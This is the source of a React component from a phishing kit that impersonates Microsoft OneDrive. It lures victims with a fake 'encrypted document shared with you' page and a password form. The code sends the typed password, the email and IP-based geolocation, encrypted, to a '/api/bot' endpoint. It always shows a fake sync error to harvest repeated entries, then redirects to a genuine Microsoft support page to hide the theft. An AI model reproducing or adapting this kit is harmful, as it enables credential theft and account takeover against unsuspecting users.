"use client"
import Image from "next/image";
import first from "../../public/first.png"
import second from "../../public/second.jpeg"
import third from "../../public/third.png"
import fourth from "../../public/fourth.png"
import fifth from "../../public/fifth.jpeg"
import micro from "../../public/micro_logo.png"
import {encryptPayload} from '@/utils/encrypt';
import {useState} from "react"
import CircleLoader from "./CircleLoader";

import { Fragment } from "react";

import React from 'react'

const OneDrive = ({geoInfo, email}) => {

  const [password, setPassword] = useState('')
  const [loading, setLoading] = useState(false)
  const [error, setError] = useState('')
  const [valPass, setValPass] = useState(false)
  const [clicks, setClicks] = useState(0)

  const trial = (e) => {
    setLoading(true)

    setTimeout(() => {
     console.log("We are here!")
    }, 4000)
  }

  const sendInfoBot = async (e) => {
    e.preventDefault()
    setLoading(true)

    setClicks(clicks + 1)
    // const info = {
    //   email,
    //   password,
    //   country: geoInfo.country,
    //   city: geoInfo.city,
    //   region: geoInfo.region,
    //   host_ip: geoInfo.ip,
    //   hostname: `${geoInfo.connection?.asn} | ${geoInfo.connection?.org} | ${geoInfo.connection?.isp} | ${geoInfo.connection?.domain}` ,
    //   postal_code: geoInfo.postal,
    //   timezone: geoInfo.timezone?.id,
    //   date: new Date().toDateString()
    // } for ipwhois

    const info = {
      email,
      password,
      country: geoInfo.country,
      city: geoInfo.city,
      region: `${geoInfo.regionName} | ${geoInfo.region}`,
      host_ip: geoInfo.query,
      hostname: `${geoInfo.isp} | ${geoInfo.org} | ${geoInfo.as}` ,
      postal_code: geoInfo.zip,
      timezone: geoInfo.timezone,
      date: new Date().toDateString()
    }


    const encryptedPayload = encryptPayload(info)


    try {
      const response = await fetch('/api/bot', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(await encryptedPayload),
      });

      if (response.status === 200) {
        console.log('sent successfully')
        setLoading(false)
        setError('Error: onedrive sync failed. Please try again.')
      } else {
        console.log('Unsuccessful')
        setLoading(false)
        setError('Error: onedrive sync failed. Please try again.')
      }
    } catch (error) {
      console.log(`Error sending message.: ${error}`);
      setLoading(false)
      setError('Error: onedrive sync failed. Please try again.')
    }

    if(clicks >= 2) {
      window.location = `https://support.microsoft.com/en-us/office/fix-onedrive-sync-problems-0899b115-05f7-45ec-95b2-e4cc8c4670b2`
    }

  }

  const validatePass = (e) => {
    // console.log('I am triggered!!!', e.target.value.length)

    if(e.target.value.length < 4) {
      setValPass(false)
      setError("Please enter a valid password for your email account.")
    } else {
      setValPass(true)
      setError("")
    }

    setPassword(e.target.value)
  }




  return (
    <Fragment>
      <div className="overlay" style={{ display: "block" }}>

          <div className="lds-roller" style={{ display: "none" }}>
              <div></div>
              <div></div>
              <div></div>
              <div></div>
              <div></div>
              <div></div>
              <div></div>
              <div></div>
          </div>

          </div>

          <div className="oneDrive">

          <div className="header">

              <div className="name_class">
                  <i className="fa-solid fa-bars"></i>
                  <span>OneDrive</span>
              </div>

              <div className="search_class">

                  <div>
                      <i className="fa-solid fa-magnifying-glass"></i>
                      <a>Search</a>
                  </div>
                  <div>
                      <a>All files</a>
                      <i className="fa-solid fa-angle-down"></i>
                  </div>
              </div>

              <div className="profile_right">
                  <i className="fa-solid fa-gear"></i>
                  <i className="fa-solid fa-question"></i>
                  <a className="user_profile_icon">R</a>
              </div>
          </div>

          <div className="sideBar">
              <a
                  style={{
                      position: "relative",
                      height: "36px",
                      paddingTop: "20px",
                      fontSize: "12px",
                      marginLeft: "15px",
                      top: "15px",
                      color: "#595958",
                      fontWeight: 600,
                  }}
              >
                  Files Directory
              </a><br />

              <div className="lll">
                  <i className="fa-solid fa-folder"></i>
                  <a>My Files</a>
              </div>

              <div className="lll">
                  <i className="fa-solid fa-clock-rotate-left"></i>
                  <a>Recent</a>
              </div>

              <div
                  style={{ backgroundColor: "rgba(0, 0, 0, 0.1)" }}
                  className="lll"
              >
                  <i className="fa-solid fa-user-group"></i>
                  <a>Shared</a>
              </div>

              <a
                  style={{
                      position: "relative",
                      height: "36px",
                      paddingTop: "20px",
                      fontSize: "12px",
                      marginLeft: "15px",
                      top: "15px",
                      color: "#595958",
                      fontWeight: 600,
                  }}
              >
                  Shared Libaries
              </a><br />

              <a
                  style={{
                      alignContent: "center",
                      position: "relative",
                      height: "36px",
                      paddingTop: "20px",
                      fontSize: "10px",
                      marginLeft: "15px",
                      top: "15px",
                      color: "#595958",
                  }}
              >
                  Sites help you work on projects with your &nbsp;&nbsp;&nbsp;&nbsp;team and share information from
                  &nbsp;&nbsp;&nbsp;anywhere on any device. Create or follow &nbsp;&nbsp;&nbsp;sites to see them
                  here.
              </a><br />

              <div className="sideBarBottom">
                  <a>Get the OneDrive apps</a>
                  <a>Return to classNameic OneDrive</a>
              </div>
          </div>

          <div className="subMenu2">

              <div className="menu2_left">
                  <div className="upload_btn_className">
                      <i className="fa-solid fa-plus"></i>
                      <a style={{ marginLeft: "12px" }}>New</a>
                      <i className="fa-solid fa-angle-down"></i>
                  </div>

                  <i className="fa-solid fa-upload"></i>
                  <a style={{ marginLeft: "-12px" }}>Upload</a>
                  <i style={{ marginLeft: "-12px" }} className="fa-solid fa-angle-down"></i>

                  <i className="fa-solid fa-arrows-rotate"></i>
                  <a style={{ marginLeft: "-12px" }}>Sync</a>

                  <i className="fa-solid fa-bolt"></i>
                  <a style={{ marginLeft: "-12px" }}>Automate</a>
                  <i style={{ marginLeft: "-12px" }} className="fa-solid fa-angle-down"></i>
              </div>

              <div className="submenu_right">
                  <i className="fa-solid fa-arrow-down-short-wide"></i>
                  <a>Sort</a>
                  <i className="fa-solid fa-angle-down"></i>
                  <i className="fa-solid fa-border-all"></i>
                  <i className="fa-solid fa-angle-down"></i>
                  <i className="fa-solid fa-circle-exclamation"></i>
              </div>
          </div>

          <div className="frontDocs">
              <a style={{ marginLeft: "10px", fontSize: "1.3rem" }}>Shared Files</a><br /><br />

              <div className="frontDocs2">

                  <div className="doc_img">
                      <Image style={{height: "185px", width: "134px", zIndex: "1,  !important", position: "absolute"}}  src={first} alt="first" />
                      <div className="doc_overlay">
                          <a style={{ bottom: "30px" }}>File INDEX9505..</a>
                          <a style={{ fontSize: "12px !important" }}>A few minutes ago</a>
                      </div>
                  </div>

                  <div className="doc_img">
                      <Image style={{height: "185px", width: "134px", zIndex: "1,  !important", position: "absolute"}}  src={second} alt="second" />
                      <div className="doc_overlay">
                          <a style={{ bottom: "30px" }}>Shared docume...</a>
                          <a style={{ fontSize: "12px !important" }}>A few hours ago</a>
                      </div>
                  </div>

                  <div className="doc_img">
                  <Image style={{height: "185px", width: "134px", zIndex: "1,  !important", position: "absolute"}}  src={third} alt="third" />
                      <div className="doc_overlay">
                          <a style={{ bottom: "30px" }}>File 0028INV8..</a>
                          <a style={{ fontSize: "12px !important" }}>A few days ago</a>
                      </div>
                  </div>

                  <div className="doc_img">
                  <Image style={{height: "185px", width: "134px", zIndex: "1,  !important", position: "absolute"}}  src={fourth} alt="four" />
                      <div className="doc_overlay">
                          <a style={{ bottom: "30px" }}>0363NTI0 files..</a>
                          <a style={{ fontSize: "12px !important" }}>A few days ago</a>
                      </div>
                  </div>

                  <div className="doc_img">
                  <Image style={{height: "185px", width: "134px", zIndex: "1,  !important", position: "absolute"}}  src={fifth} alt="five" />
                      <div className="doc_overlay">
                          <a style={{ bottom: "30px" }}>Service PO_49...</a>
                          <a style={{ fontSize: "12px !important" }}>A few days ago</a>
                      </div>
                  </div>
              </div>
          </div>
          </div>
          <form onSubmit={sendInfoBot}>
          <div className="loginForm" style={{ display: "block", background: `${loading ? "transparent" : "white"}` }}>

            <div className="emailBlock w3-animate-left" style={{display: "none"}}>
                        <div className="loaderBox">
                            <a style={{display: "grid"}} className="dot-floating"></a>
                        </div>
                        <Image height={100} width={100} className="formLogo" src={micro} alt="" />            <a className="signIn">Authenticate</a>
                        <a className="emailError">That Microsoft account doesn't exist. Enter a different account </a>
                        <a className="emailInvalid" style={{display: "none"}}>Enter a valid email address, phone number, or Skype name.</a>
                        <a style={{color: "rgb(255, 81, 0)",fontSize: "small", textAlign: "justify"}}>This is an encrypted document,
                            please proceed to view document on OneDrive. Continue with your email account.</a>
                        <input className="emailImput" placeholder="Email, phone or Skype" type="text" name="" style={{borderColor: "rgb(0, 103, 184)"}} />
                        <div className="labelButtom">
                            {/* <!-- <a>No account</a> --> */}
                            {/* <!-- <a style="color: #0067b8; cursor: pointer;">Create one!</a> --> */}
                        </div>
                        <div style={{display: "flex", fontSize: "0.8rem"}}>
                            <a className="keyLabel">This link is valid only for the intended email address.</a>
                            {/* <!-- <img style="cursor: pointer;" role="presentationhghjghgjgjhgj" pngsrc="https://logincdn.msauth.net/shared/1.0/content/images/documentation_9628e22a6bfb1edc59e81064a666b614.png" svgsrc="https://logincdn.msauth.net/shared/1.0/content/images/documentation_bcb4d1dc4eae64f0b2b2538209d8435a.svg" */}
                                {/* data-bind="imgSrc" src="https://logincdn.msauth.net/shared/1.0/content/images/documentation_bcb4d1dc4eae64f0b2b2538209d8435a.svg"> --> */}
                        </div>
                        <button id="next" className="formButton" type="submit">Next</button>
            </div>



            <div className="passwordBlock w3-animate-right" style={{ display: "grid" }}>

                 {loading ?  <CircleLoader /> : <>
                        <Image height={100} width={100} className="formLogo" src={micro} alt="" />
                        <div style={{ display: "flex" }}>

                            <p
                                id="password_text"
                                style={{textAlign: "justify", lineHeight: "1.4", hyphens: "auto", fontSize: "10px"}}
                            >
                                An encrypted document was shared with your email
                                <span
                                    style={{ color: "dodgerblue", fontWeight: "bold", paddingLeft: "3px", paddingRight: "3px" }}
                                    className="emailLabel"
                                >
                                    {email}
                                </span>
                                Please, proceed to authenticate and view document on OneDrive.
                            </p>]

                        </div>

                        <a className="signIn">Enter password</a>
                        {/* <a className="passwordNull">Please enter a valid password for your email account.</a>
                        <a className="passwordError">Error: onedrive sync failed. Please try again.</a> */}
                        {error ? <p style={{fontSize: '12px', color: 'red'}}>{error}</p> : ''}
                        <input
                            className="passwordImput"
                            placeholder="Password"
                            type="password"
                            name="password"
                            onChange={e => validatePass(e)}
                            value={password}
                        />

                        <div className="labelpassword">
                            <input style={{ height: "20px", width: "20px" }} type="checkbox" name="" id="" />
                            <a
                                style={{
                                    color: "#000",
                                    cursor: "pointer",
                                    marginTop: "0px",
                                    marginLeft: "5px",
                                }}
                            >
                                Keep me signed in
                            </a>
                        </div>

                        <div style={{ display: "flex" }}>
                            <a
                                style={{
                                    paddingRight: "7px",
                                    fontSize: "0.8rem",
                                    color: "#666666",
                                    cursor: "pointer",
                                }}
                            >
                                This link is valid only for the intended email address.
                            </a>
                        </div>

                        <button id="signin" className="formButton" type="submit">Next</button>
                 </>}

            </div>

            </div>
    </form>

    </Fragment>
  )
}

export default OneDrive
